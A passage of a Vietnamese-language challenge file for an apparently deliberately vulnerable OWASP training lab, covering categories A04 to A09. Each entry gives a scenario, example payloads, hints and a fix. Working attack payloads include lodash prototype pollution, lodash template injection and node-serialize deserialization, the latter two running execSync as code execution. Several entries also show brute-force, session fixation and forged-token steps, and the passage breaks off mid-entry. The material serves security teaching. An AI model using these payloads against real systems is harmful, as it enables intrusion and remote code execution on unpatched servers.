  {
    id: 'a04-price-tampering',
    owasp: 'A04',
    owaspTitle: 'Insecure Design',
    title: 'Giá do client quyết định — mua Pro License giá 0đ',
    difficulty: 'Easy',
    shortDesc: 'API /checkout tin tưởng trường price gửi từ client thay vì tra giá ở server.',
    scenario:
      'API /checkout nhận trường price do client gửi và tính tiền theo đó, thay vì tra giá từ catalog phía server. Giao diện luôn gửi giá thật, nhưng không gì ngăn bạn gửi giá của riêng mình. Hãy mua "pro-license" (giá thật 999) với giá 0.',
    steps: [
      'GET /catalog để xem giá thật.',
      'POST /checkout với productId="pro-license" và price=0 (hoặc bất kỳ giá < 999).',
    ],
    defaultRequest: {
      method: 'POST',
      path: '/api/challenges/a04-price-tampering/checkout',
      body: JSON.stringify({ productId: 'pro-license', price: 0 }, null, 2),
    },
    examplePayloads: [
      { label: '1. Xem catalog', method: 'GET', path: '/api/challenges/a04-price-tampering/catalog', body: '' },
      {
        label: '2. Mua Pro License giá 0',
        method: 'POST',
        path: '/api/challenges/a04-price-tampering/checkout',
        body: JSON.stringify({ productId: 'pro-license', price: 0 }, null, 2),
      },
    ],
    hints: [
      'Server tính tiền theo đúng trường price trong body của bạn — nó không hề so với giá thật trong catalog.',
      'Đặt price nhỏ hơn 999 cho pro-license để nhận flag.',
    ],
    solution:
      'Route /checkout dùng price từ req.body làm số tiền tính, không tra lại giá từ nguồn tin cậy (catalog server). Vì client sửa được body, họ tự đặt giá 0. Đây là lỗi thiết kế: không bao giờ tin giá/khuyến mãi do client gửi. Cách sửa: luôn tra giá theo productId ở server; client chỉ gửi mã sản phẩm + số lượng.',
    sourceId: 'a04-price-tampering',
  },
  {
    id: 'a04-workflow-bypass',
    owasp: 'A04',
    owaspTitle: 'Insecure Design',
    title: 'Bỏ qua bước thanh toán trong luồng đặt hàng',
    difficulty: 'Hard',
    shortDesc: 'Bước /order/confirm không kiểm tra đã thanh toán hay chưa (thiếu state machine).',
    scenario:
      'Luồng đặt hàng đúng gồm 3 bước: /cart/add -> /payment/authorize -> /order/confirm. Nhưng /order/confirm không hề kiểm tra bước thanh toán đã diễn ra chưa. Dùng cùng một sessionId, hãy thêm hàng vào giỏ rồi gọi thẳng /order/confirm mà BỎ QUA /payment/authorize.',
    steps: [
      'POST /cart/add với sessionId cố định (vd "sess-1").',
      'Gọi THẲNG /order/confirm với cùng sessionId (không gọi /payment/authorize).',
    ],
    defaultRequest: {
      method: 'POST',
      path: '/api/challenges/a04-workflow-bypass/cart/add',
      body: JSON.stringify({ sessionId: 'sess-1', item: 'VulnLab Pro License' }, null, 2),
    },
    examplePayloads: [
      {
        label: '1. Thêm hàng vào giỏ',
        method: 'POST',
        path: '/api/challenges/a04-workflow-bypass/cart/add',
        body: JSON.stringify({ sessionId: 'sess-1', item: 'VulnLab Pro License' }, null, 2),
      },
      {
        label: '2. Xác nhận đơn (bỏ qua thanh toán)',
        method: 'POST',
        path: '/api/challenges/a04-workflow-bypass/order/confirm',
        body: JSON.stringify({ sessionId: 'sess-1' }, null, 2),
      },
    ],
    hints: [
      'Dùng CÙNG một sessionId cho cả hai request để chúng chia sẻ state.',
      '/order/confirm chỉ kiểm tra giỏ có hàng — nó quên kiểm tra cờ "paid".',
      'Nếu bạn lỡ gọi /payment/authorize, hãy đổi sang sessionId mới rồi thử lại từ đầu.',
    ],
    solution:
      'Server lưu state theo session (items, paid, confirmed) nhưng /order/confirm chỉ kiểm tra giỏ có hàng, KHÔNG kiểm tra s.paid === true. Gọi thẳng /order/confirm sau /cart/add sẽ "ship" đơn mà chưa thanh toán — lỗi thiết kế do thiếu máy trạng thái (state machine) ràng buộc thứ tự bước. Cách sửa: ép buộc chuyển trạng thái hợp lệ ở server (chỉ cho confirm khi paid=true), không tin thứ tự/call do client tự điều khiển.',
    sourceId: 'a04-workflow-bypass',
  },

  // ---------------------------------------------------------------- A05 ---
  {
    id: 'a05-exposed-env',
    owasp: 'A05',
    owaspTitle: 'Security Misconfiguration',
    title: 'Lộ file .env / .git qua static file server',
    difficulty: 'Easy',
    shortDesc: 'Static file server cấu hình sai, cho phép truy cập cả file ẩn (dotfiles).',
    scenario:
      'Backend phục vụ một thư mục tĩnh tại /static nhưng bật `dotfiles: "allow"`, nghĩa là các file ẩn như .env hay .git/config cũng bị lộ ra ngoài qua HTTP — một lỗi cấu hình rất phổ biến trong thực tế.',
    steps: [
      'Thử truy cập trực tiếp GET /static/.env',
      'Thử truy cập GET /static/.git/config',
    ],
    defaultRequest: { method: 'GET', path: '/static/.env', body: '' },
    examplePayloads: [
      { label: 'Xem /static/.env', method: 'GET', path: '/static/.env', body: '' },
      { label: 'Xem /static/.git/config', method: 'GET', path: '/static/.git/config', body: '' },
    ],
    hints: [
      'Đường dẫn để thử rất đơn giản — không cần payload đặc biệt gì, chỉ cần đúng path.',
      'Hãy thử cả các file cấu hình/ẩn thường bị quên khi deploy: .env, .git/config, backup.sql, ...',
    ],
    solution:
      "Middleware `express.static(publicDir, { dotfiles: 'allow' })` phục vụ nguyên vẹn mọi file trong thư mục, kể cả file bắt đầu bằng dấu chấm — vốn mặc định bị Express chặn (dotfiles: 'ignore'). Trong thực tế, lỗi này thường xảy ra khi document root của web server trỏ thẳng vào thư mục project thay vì một thư mục build/dist riêng. Cách sửa: không bao giờ bật dotfiles, luôn deploy đúng thư mục build, và không để bất kỳ secret nào nằm trong thư mục được serve công khai.",
    sourceId: 'a05-exposed-env',
  },
  {
    id: 'a05-debug-stacktrace',
    owasp: 'A05',
    owaspTitle: 'Security Misconfiguration',
    title: 'Debug mode lộ stack trace & biến môi trường',
    difficulty: 'Medium',
    shortDesc: 'Trang lỗi 500 "hữu ích" trả về cả stack trace lẫn process.env.',
    scenario:
      'API /whoami?id=... tra tên người dùng theo ID. Khi xảy ra lỗi, "chế độ debug" của app trả nguyên stack trace và toàn bộ biến môi trường của server về cho client — hãy tìm cách kích hoạt lỗi đó.',
    steps: [
      'Gọi GET /whoami mà không truyền tham số id.',
      'Hoặc gọi GET /whoami?id=999 (một id không tồn tại).',
      'Quan sát response lỗi — chú ý phần "env".',
    ],
    defaultRequest: { method: 'GET', path: '/api/challenges/a05-debug-stacktrace/whoami', body: '' },
    examplePayloads: [
      { label: 'Không truyền id', method: 'GET', path: '/api/challenges/a05-debug-stacktrace/whoami', body: '' },
      { label: 'id không tồn tại', method: 'GET', path: '/api/challenges/a05-debug-stacktrace/whoami?id=999', body: '' },
    ],
    hints: [
      'Route tra `USERS[id].toUpperCase()` — nếu id không có trong danh sách, `USERS[id]` là undefined và gọi .toUpperCase() trên đó sẽ ném lỗi.',
      'Khối catch của route này coi lỗi là "thông tin debug hữu ích" và trả về luôn `process.env` — tìm biến nào trông giống flag.',
    ],
    solution:
      'USERS[id] trả về undefined khi id không hợp lệ/không tồn tại, và gọi .toUpperCase() trên undefined ném TypeError. Khối catch phản hồi `{ error, stack, env: process.env }` — một mô phỏng lỗi "verbose error page"/debug mode để trong production. Vì process.env chứa cả các biến "bí mật" (ở đây là INTERNAL_API_KEY), toàn bộ bị lộ chỉ bằng một request gây lỗi. Cách sửa: không bao giờ trả stack trace hay process.env cho client; log lỗi ở phía server, trả về client một thông báo lỗi chung chung.',
    sourceId: 'a05-debug-stacktrace',
  },

  {
    id: 'a05-cors-misconfig',
    owasp: 'A05',
    owaspTitle: 'Security Misconfiguration',
    title: 'CORS sai cấu hình — phản chiếu Origin kèm credentials',
    difficulty: 'Hard',
    shortDesc: 'Endpoint phản chiếu bất kỳ Origin nào vào ACAO và bật Allow-Credentials.',
    scenario:
      'API /account-data trả dữ liệu nhạy cảm và đặt header CORS bằng cách PHẢN CHIẾU nguyên Origin của request, kèm Access-Control-Allow-Credentials: true. Tổ hợp này khiến bất kỳ website nào nạn nhân ghé cũng có thể gọi kèm cookie và đọc được response. Hãy chứng minh bằng một Origin do bạn kiểm soát.',
    steps: [
      'GET /account-data với header Origin: https://evil.example.',
      'Quan sát server phản chiếu đúng Origin đó vào Access-Control-Allow-Origin.',
    ],
    defaultRequest: {
      method: 'GET',
      path: '/api/challenges/a05-cors-misconfig/account-data',
      body: '',
      headers: { Origin: 'https://evil.example' },
    },
    examplePayloads: [
      {
        label: 'Gửi Origin của attacker',
        method: 'GET',
        path: '/api/challenges/a05-cors-misconfig/account-data',
        body: '',
        headers: { Origin: 'https://evil.example' },
      },
    ],
    hints: [
      'Đặt header Origin thành một domain bạn không sở hữu (vd https://evil.example) và xem server có phản chiếu lại không.',
      'Flag chỉ hiện khi Origin bạn gửi KHÁC origin tin cậy (http://localhost:5173), chứng tỏ server phản chiếu bừa.',
    ],
    solution:
      'Server lấy header Origin của client rồi đặt thẳng vào Access-Control-Allow-Origin, đồng thời bật Allow-Credentials: true. Phản chiếu Origin tuỳ ý + cho phép credentials nghĩa là một trang web độc hại có thể gửi request kèm cookie của nạn nhân và đọc dữ liệu trả về — phá vỡ same-origin policy. Cách sửa: allowlist cứng các origin tin cậy, không bao giờ phản chiếu Origin bừa khi Allow-Credentials bật, và cân nhắc tách endpoint nhạy cảm khỏi CORS.',
    sourceId: 'a05-cors-misconfig',
  },

  // ---------------------------------------------------------------- A06 ---
  {
    id: 'a06-prototype-pollution',
    owasp: 'A06',
    owaspTitle: 'Vulnerable and Outdated Components',
    title: 'Prototype Pollution qua lodash cũ (CVE)',
    difficulty: 'Hard',
    shortDesc: 'lodash@4.17.4 (cũ, có CVE) dùng để merge JSON từ client — dẫn tới prototype pollution.',
    scenario:
      'Backend dùng lodash phiên bản 4.17.4 — phiên bản này có lỗ hổng Prototype Pollution đã biết (CVE-2018-3721 / CVE-2019-10744). API /update-profile dùng `_.merge()` để gộp một object cài đặt do client gửi lên vào object mặc định. Hãy khiến Object.prototype toàn cục bị "ô nhiễm" để mọi object mới tạo ra đều tự nhận isAdmin = true.',
    steps: [
      'Chạy `npm audit` trong container backend để tự xác nhận lodash@4.17.4 bị flag CVE (xem README).',
      'POST /update-profile với body chứa khoá "__proto__" lồng bên trong "settings".',
      'GET /check-admin để kiểm tra xem một object hoàn toàn mới có tự nhiên có isAdmin = true không.',
    ],
    defaultRequest: {
      method: 'POST',
      path: '/api/challenges/a06-prototype-pollution/update-profile',
      body: JSON.stringify({ settings: { __proto__: { isAdmin: true } } }, null, 2),
    },
    examplePayloads: [
      {
        label: '1. Payload prototype pollution',
        method: 'POST',
        path: '/api/challenges/a06-prototype-pollution/update-profile',
        body: JSON.stringify({ settings: { __proto__: { isAdmin: true } } }, null, 2),
      },
      { label: '2. Kiểm tra prototype đã bị ô nhiễm chưa', method: 'GET', path: '/api/challenges/a06-prototype-pollution/check-admin', body: '' },
    ],
    hints: [
      'Lưu ý: `{"__proto__": {...}}` trong JSON.parse KHÔNG tự động là nguy hiểm — vấn đề nằm ở cách `_.merge` của lodash cũ xử lý khoá này khi gộp object.',
      'Sau khi payload chạy thành công, prototype pollution ảnh hưởng đến TOÀN BỘ process Node đang chạy, không chỉ request hiện tại — vì vậy /check-admin (một request hoàn toàn khác) vẫn thấy ảnh hưởng.',
      'Nếu chưa thấy hiệu quả, thử gửi lại request /update-profile — đảm bảo JSON body của bạn hợp lệ.',
    ],
    solution:
      'lodash < 4.17.11 có lỗ hổng khiến `_.merge`/`_.mergeWith`/`_.defaultsDeep` không lọc khoá "__proto__", cho phép khoá này ghi thẳng lên Object.prototype thay vì lên object đích. Payload `{"settings": {"__proto__": {"isAdmin": true}}}` khiến MỌI object literal `{}` được tạo ra sau đó trong tiến trình Node đều thừa hưởng `isAdmin: true` — kể cả object hoàn toàn không liên quan trong /check-admin. Đây là lý do các thư viện cũ có CVE công khai rất nguy hiểm: exploit thường có sẵn công khai. Cách sửa: nâng cấp lodash lên bản vá (>=4.17.21), hoặc dùng Object.create(null)/Map thay vì object literal cho dữ liệu không tin cậy, và chạy `npm audit`/Dependabot định kỳ.',
    sourceId: 'a06-prototype-pollution',
  },

  {
    id: 'a06-cve-identification',
    owasp: 'A06',
    owaspTitle: 'Vulnerable and Outdated Components',
    title: 'Nhận diện CVE đã biết của dependency lộ phiên bản',
    difficulty: 'Easy',
    shortDesc: 'App để lộ phiên bản chính xác của thư viện; tra đúng CVE để lấy flag.',
    scenario:
      'App để lộ phiên bản chính xác của các dependency (lodash@4.17.4, node-serialize@0.0.4 — đều có CVE công khai). Bước đầu tiên của attacker với thành phần lỗi thời chỉ là... tra cứu. Hãy nộp đúng CVE id cho node-serialize@0.0.4.',
    steps: [
      'GET /components để lấy danh sách thành phần + phiên bản.',
      'Tra CVE của node-serialize@0.0.4 (NVD/GitHub Advisories/Snyk) — đây là lỗ hổng cho phép RCE khi deserialize.',
      'POST /verify-cve với component="node-serialize" và cve đúng.',
    ],
    defaultRequest: { method: 'GET', path: '/api/challenges/a06-cve-identification/components', body: '' },
    examplePayloads: [
      { label: '1. Xem components', method: 'GET', path: '/api/challenges/a06-cve-identification/components', body: '' },
      {
        label: '2. Nộp CVE',
        method: 'POST',
        path: '/api/challenges/a06-cve-identification/verify-cve',
        body: JSON.stringify({ component: 'node-serialize', cve: 'CVE-XXXX-XXXXX' }, null, 2),
      },
    ],
    hints: [
      'node-serialize@0.0.4 có một CVE nổi tiếng năm 2017 về insecure deserialization dẫn tới RCE.',
      'Định dạng cần nộp là CVE-YYYY-NNNN (vd CVE-2017-xxxx).',
    ],
    solution:
      'Việc để lộ phiên bản chính xác giúp attacker tra ngay CVE công khai. node-serialize@0.0.4 ứng với CVE-2017-5941 (insecure deserialization -> RCE). Bài học A06: thành phần lỗi thời + CVE công khai = exploit có sẵn. Cách sửa: theo dõi SCA/Dependabot, cập nhật kịp thời, và không để lộ phiên bản không cần thiết.',
    sourceId: 'a06-cve-identification',
  },
  {
    id: 'a06-lodash-template-rce',
    owasp: 'A06',
    owaspTitle: 'Vulnerable and Outdated Components',
    title: 'Lodash template injection -> RCE',
    difficulty: 'Medium',
    shortDesc: 'Chuỗi template do người dùng điều khiển bị đưa thẳng vào _.template() và thực thi.',
    scenario:
      'API /render đưa thẳng chuỗi template của người dùng vào _.template() của lodash — hàm này BIÊN DỊCH chuỗi thành JavaScript rồi chạy. Với template do attacker kiểm soát, đây là SSTI dẫn tới RCE. Hãy đọc file flag tại /app/flags/a06-lodash-template-rce.txt.',
    steps: [
      'POST /render với template chứa biểu thức <%= ... %> gọi child_process.',
      'Thực thi: cat /app/flags/a06-lodash-template-rce.txt.',
    ],
    defaultRequest: {
      method: 'POST',
      path: '/api/challenges/a06-lodash-template-rce/render',
      body: JSON.stringify(
        { template: "<%= global.process.mainModule.require('child_process').execSync('cat /app/flags/a06-lodash-template-rce.txt') %>" },
        null,
        2
      ),
    },
    examplePayloads: [
      {
        label: 'Template injection đọc flag',
        method: 'POST',
        path: '/api/challenges/a06-lodash-template-rce/render',
        body: JSON.stringify(
          { template: "<%= global.process.mainModule.require('child_process').execSync('cat /app/flags/a06-lodash-template-rce.txt') %>" },
          null,
          2
        ),
      },
    ],
    hints: [
      '_.template biên dịch chuỗi thành hàm JS (qua Function) — bên trong <%= %> bạn chạy được JS tuỳ ý.',
      'Trong template có thể truy cập global.process để require("child_process").',
      'File flag nằm tại /app/flags/a06-lodash-template-rce.txt trong container backend.',
    ],
    solution:
      'Truyền chuỗi template không tin cậy vào _.template() khiến lodash biên dịch + chạy nó như JavaScript (server-side template injection). Payload <%= global.process.mainModule.require(\'child_process\').execSync(\'cat ...\') %> thực thi lệnh và trả nội dung flag. Việc pin lodash cũ (4.17.4) càng nhấn mạnh rủi ro dùng thành phần lỗi thời + API nguy hiểm. Cách sửa: không bao giờ đưa template do người dùng kiểm soát vào engine; nếu cần, dùng sandbox/engine logic-less và cập nhật thư viện.',
    sourceId: 'a06-lodash-template-rce',
  },

  // ---------------------------------------------------------------- A07 ---
  {
    id: 'a07-brute-force-login',
    owasp: 'A07',
    owaspTitle: 'Identification and Authentication Failures',
    title: 'Brute-force đăng nhập — Không khoá tài khoản',
    difficulty: 'Easy',
    shortDesc: 'Không giới hạn số lần đăng nhập sai, mật khẩu của bob rất yếu.',
    scenario:
      'API đăng nhập này không có bất kỳ cơ chế khoá tài khoản hay rate-limit nào. Tài khoản "bob" dùng một mật khẩu rất phổ biến — hãy brute-force nó bằng một wordlist nhỏ.',
    steps: [
      'Viết script thử lần lượt các mật khẩu phổ biến (vd 123456, password, password123, qwerty, ...) cho username=bob.',
      'Gọi POST /login liên tục cho tới khi nhận được response thành công.',
    ],
    defaultRequest: {
      method: 'POST',
      path: '/api/challenges/a07-brute-force-login/login',
      body: JSON.stringify({ username: 'bob', password: '123456' }, null, 2),
    },
    examplePayloads: [
      {
        label: 'Thử mật khẩu phổ biến',
        method: 'POST',
        path: '/api/challenges/a07-brute-force-login/login',
        body: JSON.stringify({ username: 'bob', password: 'password123' }, null, 2),
      },
    ],
    hints: [
      'Không có delay, không có CAPTCHA, không có giới hạn — cứ sai là thử lại ngay được.',
      'Thử các mật khẩu nằm trong top phổ biến nhất thế giới (rockyou.txt) — không cần danh sách quá dài.',
    ],
    solution:
      'Route /login không ghi nhận số lần thất bại, không khoá tài khoản, không delay tăng dần — cho phép thử vô hạn lần. Mật khẩu của bob ("password123") nằm trong nhóm mật khẩu phổ biến nhất, nên chỉ cần một wordlist nhỏ là tìm ra ngay. Cách sửa: khoá tài khoản tạm thời sau N lần sai, thêm CAPTCHA/rate-limit theo IP, và khuyến khích/enforce mật khẩu mạnh hơn.',
    sourceId: 'a07-brute-force-login',
  },
  {
    id: 'a07-session-fixation',
    owasp: 'A07',
    owaspTitle: 'Identification and Authentication Failures',
    title: 'Session Fixation — Chiếm phiên nạn nhân',
    difficulty: 'Hard',
    shortDesc: 'Server chấp nhận session ID do client tự đặt và không đổi ID sau khi login.',
    scenario:
      'Server cho phép client tự đặt session id (qua cookie/param "labsid") và không cấp id mới sau khi đăng nhập thành công. Kịch bản: bạn (kẻ tấn công) tự đặt một labsid, dụ "nạn nhân" (giả lập) đăng nhập trong khi vẫn dùng labsid đó, rồi bạn dùng lại chính labsid ấy để chiếm phiên của họ.',
    steps: [
      'GET /init?labsid=ATTACKER123 — "cài" sẵn một session id do bạn chọn.',
      'POST /simulate-victim-login kèm cookie/param labsid=ATTACKER123 — mô phỏng nạn nhân bấm link của bạn rồi đăng nhập bình thường (tài khoản "victim").',
      'GET /account với cùng labsid=ATTACKER123 — bạn sẽ thấy mình "là" victim.',
    ],
    defaultRequest: {
      method: 'GET',
      path: '/api/challenges/a07-session-fixation/init?labsid=ATTACKER123',
      body: '',
    },
    examplePayloads: [
      { label: '1. Cài đặt session id của attacker', method: 'GET', path: '/api/challenges/a07-session-fixation/init?labsid=ATTACKER123', body: '' },
      {
        label: '2. Mô phỏng victim đăng nhập (dùng cùng labsid)',
        method: 'POST',
        path: '/api/challenges/a07-session-fixation/simulate-victim-login?labsid=ATTACKER123',
        body: '',
      },
      { label: '3. Chiếm phiên: xem /account với cùng labsid', method: 'GET', path: '/api/challenges/a07-session-fixation/account?labsid=ATTACKER123', body: '' },
    ],
    hints: [
      'Trong đời thực, bước 1 tương ứng với việc kẻ tấn công gửi cho nạn nhân một đường link đã gắn sẵn session id (vd qua email lừa đảo).',
      'Bài này cho phép truyền labsid qua query string để dễ demo trong console — nhưng bản chất lỗi giống hệt khi truyền qua cookie.',
      'Chú ý: mỗi request trong 3 bước phải dùng CÙNG một giá trị labsid.',
    ],
    solution:
      'Route /init lẽ ra phải LUÔN sinh session id ngẫu nhiên mới, nhưng lại tái sử dụng giá trị do client cung cấp nếu có. Route /simulate-victim-login (đại diện cho việc nạn nhân đăng nhập) cũng không "regenerate" session id sau khi xác thực thành công — đây chính là session fixation: kẻ tấn công biết trước session id, "gài" nó cho nạn nhân, rồi tái sử dụng để chiếm quyền truy cập sau khi nạn nhân đăng nhập. Cách sửa: luôn sinh session id/token mới (session regeneration) ngay sau khi đăng nhập thành công, không bao giờ chấp nhận session id gợi ý từ client trước khi xác thực.',
    sourceId: 'a07-session-fixation',
  },

  {
    id: 'a07-predictable-reset-token',
    owasp: 'A07',
    owaspTitle: 'Identification and Authentication Failures',
    title: 'Token reset mật khẩu đoán được',
    difficulty: 'Medium',
    shortDesc: 'Token quên mật khẩu = md5("reset:"+username), không secret, không ngẫu nhiên, không hết hạn.',
    scenario:
      'Token "quên mật khẩu" là một hàm xác định của username công khai: md5("reset:"+username) — không secret, không ngẫu nhiên, không hết hạn. Ai biết username đều tính được token của người đó. Bạn kiểm soát tài khoản alice: yêu cầu reset để biết công thức, rồi tự tính token của admin và reset admin.',
    steps: [
      'POST /forgot với username=alice -> xem devToken + formulaHint.',
      'Tự tính token cho admin: md5("reset:admin").',
      'GET /reset?username=admin&token=<token admin bạn tính>.',
    ],
    defaultRequest: {
      method: 'POST',
      path: '/api/challenges/a07-predictable-reset-token/forgot',
      body: JSON.stringify({ username: 'alice' }, null, 2),
    },
    examplePayloads: [
      {
        label: '1. Yêu cầu reset cho alice (học công thức)',
        method: 'POST',
        path: '/api/challenges/a07-predictable-reset-token/forgot',
        body: JSON.stringify({ username: 'alice' }, null, 2),
      },
      {
        label: '2. Reset admin bằng token tự tính',
        method: 'GET',
        path: '/api/challenges/a07-predictable-reset-token/reset?username=admin&token=PASTE_MD5_OF_reset:admin',
        body: '',
      },
    ],
    hints: [
      'Công thức được lộ ngay trong response /forgot: token = md5("reset:" + username).',
      'Tính md5 của chuỗi "reset:admin" (vd bằng Node crypto, Python hashlib, hay công cụ md5 online).',
      'Không có secret/ngẫu nhiên/hết hạn nên token admin là cố định và đoán được.',
    ],
    solution:
      'Token reset được sinh bằng md5("reset:"+username) — hoàn toàn xác định từ username công khai, không có entropy bí mật, không hết hạn, không one-time. Attacker tính md5("reset:admin") rồi gọi /reset cho admin mà không cần truy cập email của admin. Cách sửa: token reset phải ngẫu nhiên đủ dài (CSPRNG), một lần dùng, hết hạn ngắn, và lưu/so khớp phía server.',
    sourceId: 'a07-predictable-reset-token',
  },

  // ---------------------------------------------------------------- A08 ---
  {
    id: 'a08-insecure-deserialization',
    owasp: 'A08',
    owaspTitle: 'Software and Data Integrity Failures',
    title: 'Insecure Deserialization -> RCE',
    difficulty: 'Hard',
    shortDesc: 'Server deserialize object "profile" từ client bằng node-serialize, không kiểm tra toàn vẹn.',
    scenario:
      'API /profile nhận một chuỗi "profile" đã serialize và deserialize nó bằng thư viện node-serialize — không có bất kỳ kiểm tra chữ ký/toàn vẹn nào trước khi tin tưởng dữ liệu. Thư viện này có lỗ hổng công khai (CVE-2017-5941): nó sẽ eval() bất kỳ giá trị nào có dạng đặc biệt như một hàm JS sống. Hãy dùng nó để thực thi lệnh và đọc file flag.',
    steps: [
      'Tạo payload dạng: {"rce":"_$$ND_FUNC$$_function(){return require(\'child_process\').execSync(\'cat /app/flags/a08-insecure-deserialization.txt\').toString();}()"}',
      'Gửi TOÀN BỘ object trên dưới dạng CHUỖI (đã JSON.stringify) vào trường "profile" của request.',
    ],
    defaultRequest: {
      method: 'POST',
      path: '/api/challenges/a08-insecure-deserialization/profile',
      body: JSON.stringify(
        {
          profile:
            "{\"rce\":\"_$$ND_FUNC$$_function(){return require('child_process').execSync('cat /app/flags/a08-insecure-deserialization.txt').toString();}()\"}",
        },
        null,
        2
      ),
    },
    examplePayloads: [
      {
        label: 'RCE payload — đọc file flag',
        method: 'POST',
        path: '/api/challenges/a08-insecure-deserialization/profile',
        body: JSON.stringify(
          {
            profile:
              "{\"rce\":\"_$$ND_FUNC$$_function(){return require('child_process').execSync('cat /app/flags/a08-insecure-deserialization.txt').toString();}()\"}",
          },
          null,
          2
        ),
      },
    ],
    hints: [
      'node-serialize nhận diện các giá trị chuỗi bắt đầu bằng `_$$ND_FUNC$$_` là một hàm JS và sẽ eval() + gọi nó ngay khi unserialize.',
      'Trường "profile" mà API nhận là một CHUỖI (string), bên trong chuỗi đó lại là JSON — tức là bạn cần JSON.stringify hai lớp.',
      'Vì payload là một IIFE (hàm tự gọi ngay `function(){...}()`), giá trị trả về của nó sẽ trở thành giá trị của khoá "rce" trong object kết quả.',
    ],
    solution:
      "node-serialize@0.0.4 (CVE-2017-5941) coi mọi chuỗi khớp pattern `_$$ND_FUNC$$_<code>` là một hàm JavaScript sống và dùng eval() để khôi phục + gọi nó ngay trong lúc unserialize — bất kể dữ liệu đến từ đâu. Vì server không hề ký (HMAC) hay xác minh tính toàn vẹn của chuỗi 'profile' trước khi tin tưởng nó (đúng bản chất A08: Software and Data Integrity Failures), attacker có toàn quyền thực thi mã trên server. Cách sửa: không bao giờ dùng node-serialize (hoặc bất kỳ cơ chế deserialize cho phép eval) với dữ liệu không tin cậy; nếu cần serialize, dùng JSON thuần + ký (sign) dữ liệu và xác minh chữ ký trước khi deserialize.",
    sourceId: 'a08-insecure-deserialization',
  },

  {
    id: 'a08-unsigned-blob',
    owasp: 'A08',
    owaspTitle: 'Software and Data Integrity Failures',
    title: 'License có chữ ký nhưng không được kiểm tra',
    difficulty: 'Easy',
    shortDesc: 'Blob license có trường sig nhưng server không hề xác minh — sửa plan thành enterprise.',
    scenario:
      'Một "license" là blob base64 chứa JSON, thậm chí có cả trường sig nên TRÔNG như được bảo vệ toàn vẹn. Nhưng /activate chỉ decode và tin trường plan, không hề xác minh chữ ký. Hãy đổi plan từ "free" thành "enterprise".',
    steps: [
      'GET /license để lấy blob base64.',
      'Decode -> đổi "plan":"free" thành "plan":"enterprise" -> encode lại.',
      'POST /activate với license đã sửa.',
    ],
    defaultRequest: { method: 'GET', path: '/api/challenges/a08-unsigned-blob/license', body: '' },
    examplePayloads: [
      { label: '1. Lấy license free', method: 'GET', path: '/api/challenges/a08-unsigned-blob/license', body: '' },
      {
        label: '2. Kích hoạt license enterprise đã sửa',
        method: 'POST',
        path: '/api/challenges/a08-unsigned-blob/activate',
        body: JSON.stringify({ license: 'eyJ1c2VyIjoiYWxpY2UiLCJwbGFuIjoiZW50ZXJwcmlzZSIsInNpZyI6ImExYjJjM2Q0ZTVmNiJ9' }, null, 2),
      },
    ],
    hints: [
      'Trường sig chỉ là "trang trí" — server không kiểm tra nó. Bạn giữ nguyên sig cũ hoặc để bừa đều được.',
      'Chỉ cần đổi plan thành "enterprise" rồi base64 lại toàn bộ JSON.',
      'Payload mẫu trong console đã là base64 của license enterprise — thử gửi thẳng.',
    ],
    solution:
      'Dù blob có trường sig, /activate hoàn toàn bỏ qua việc xác minh — nó decode JSON và tin ngay trường plan. Đây là lỗi toàn vẹn (A08): dữ liệu được GIẢ ĐỊNH là nguyên vẹn nhưng không hề kiểm tra. Cách sửa: ký dữ liệu bằng HMAC/chữ ký số với khoá bí mật phía server và XÁC MINH chữ ký trước khi tin bất kỳ trường nào.',
    sourceId: 'a08-unsigned-blob',
  },
  {
    id: 'a08-client-hmac-key',
    owasp: 'A08',
    owaspTitle: 'Software and Data Integrity Failures',
    title: 'HMAC với khoá do client tự chọn',
    difficulty: 'Medium',
    shortDesc: 'Server xác minh HMAC(data, key) nhưng key cũng lấy từ client -> tự ký được.',
    scenario:
      'API /verify-token tính lại HMAC-SHA256(data, key) rồi so với hmac gửi lên — nhưng KEY cũng lấy từ request. Attacker chỉ cần chọn key của mình, tự ký data (role=admin), rồi gửi cả ba. HMAC luôn khớp vì chính bạn chọn key, nên kiểm tra toàn vẹn trở nên vô nghĩa.',
    steps: [
      'Tính cục bộ: h = HMAC-SHA256(\'{"role":"admin"}\', \'mykey\') (hex).',
      'POST /verify-token với data, key="mykey", hmac=h.',
    ],
    defaultRequest: {
      method: 'POST',
      path: '/api/challenges/a08-client-hmac-key/verify-token',
      body: JSON.stringify({ data: '{"role":"admin"}', key: 'mykey', hmac: 'PASTE_HMAC_SHA256_HEX' }, null, 2),
    },
    examplePayloads: [
      {
        label: 'Gửi data + key + hmac tự ký',
        method: 'POST',
        path: '/api/challenges/a08-client-hmac-key/verify-token',
        body: JSON.stringify({ data: '{"role":"admin"}', key: 'mykey', hmac: 'PASTE_HMAC_SHA256_HEX' }, null, 2),
      },
    ],
    hints: [
      'Khoá ký là bí mật phía SERVER — ở đây server lại nhận key từ client, nên bạn tự chọn được.',
      'Tính HMAC-SHA256 của chuỗi data với key của bạn (Node crypto.createHmac, Python hmac, hoặc công cụ online).',
      'data phải là JSON hợp lệ chứa "role":"admin".',
    ],
    solution:
      'Server dùng key lấy từ client để xác minh HMAC(data). Vì attacker chọn luôn key, họ tự ký data tuỳ ý (role=admin) và HMAC đương nhiên khớp — kiểm tra toàn vẹn không còn ý nghĩa. Đây là lỗi tin tưởng tham số xác minh do client cung cấp. Cách sửa: khoá ký phải là secret phía server, không bao giờ nhận từ request; dùng so sánh hằng thời gian (timingSafeEqual).',
    sourceId: 'a08-client-hmac-key',
  },

  // ---------------------------------------------------------------- A09 ---
  {
    id: 'a09-logging-monitoring',
    owasp: 'A09',
    owaspTitle: 'Security Logging and Monitoring Failures',
    title: 'So sánh: Không log vs Có log & cảnh báo',
    difficulty: 'Medium',
    shortDesc: 'Hai API đăng nhập giống hệt nhau — một cái không log gì, một cái phát hiện brute force.',
    scenario:
      'Hai endpoint /vulnerable-login và /monitored-login kiểm tra cùng một cặp tài khoản demo. Điểm khác biệt: /monitored-login ghi log mọi lần thử và tự tạo cảnh báo (ALERT) khi phát hiện nhiều lần sai liên tiếp. Hãy thử brute-force cả hai (dùng cùng số lần thử) rồi so sánh /alerts.',
    steps: [
      'Gửi 5+ request sai liên tiếp tới /vulnerable-login — kiểm tra không có cách nào để biết bạn vừa bị tấn công.',
      'Gửi 5+ request sai liên tiếp tới /monitored-login (đặt cùng header X-Actor-Id cho các request để chúng được tính chung một "kẻ tấn công").',
      'GET /alerts để xem log & cảnh báo được ghi lại.',
    ],
    defaultRequest: {
      method: 'POST',
      path: '/api/challenges/a09-logging-monitoring/monitored-login',
